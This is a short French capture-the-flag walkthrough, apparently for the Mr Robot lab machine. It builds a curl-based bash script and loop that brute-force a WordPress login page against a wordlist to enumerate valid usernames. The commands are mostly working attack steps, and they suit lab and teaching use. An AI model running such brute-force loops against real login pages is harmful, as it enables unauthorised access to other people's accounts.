Nous savons maintenant détecter une tentative de login avec un user qui n'existe pas.
Nous pouvons brute-forcer le login pour trouver un login.

1/ Creer un fichier avec notre post
Créons un fichier bash qui lance la commande curl en prenant le login et le password en paramètre.
````
cat go_post
curl -b cookies.txt -c cookies.txt -d paramlogin=$1 -d parampassword=$2 -d rememberme=false -d wp-submit=Log+In -d redirect_to=http://mrrobot/wp-admin -d testcookie=1 http://mrrobot/wp-login.php
````
Lançons le...
````
./go_post login password | grep nvalid
% Total % Received 
100 3860 ..
````
Quand il est redirigé dans un pipe, curl devient trop bavard.
ajoutons l'option -s pour qu'il soit silencieux
Et affichons sur la même ligne le login, le password et le résultat du curl.
un grep nvalid permettra de filtrer les login invalides, un grep -v nvalid permettra de filtrer ceux qui ne le sont pas..
````
cat go_post
echo $1 $2 $(curl -s -b cookies.txt -c cookies.txt -d paramlogin=$1 -d parampassword=$2 -d rememberme=false -d wp-submit=Log+In -d redirect_to=http://mrrobot/wp-admin -d testcookie=1 http://mrrobot/wp-login.php)
./go_post login password | grep nvalid
````

2/ Faire une boucle en bash sur le dictionnaire
````
for login in $(cat dictionnaire.txt); do echo $login; done
````

3/ Appeler le script dans la boucle
````
for login in $(cat fsocity.dic); do echo $login; ./go_post $login password | grep -v nvalid; done
````
Le flag est la valeur du login trouvé.
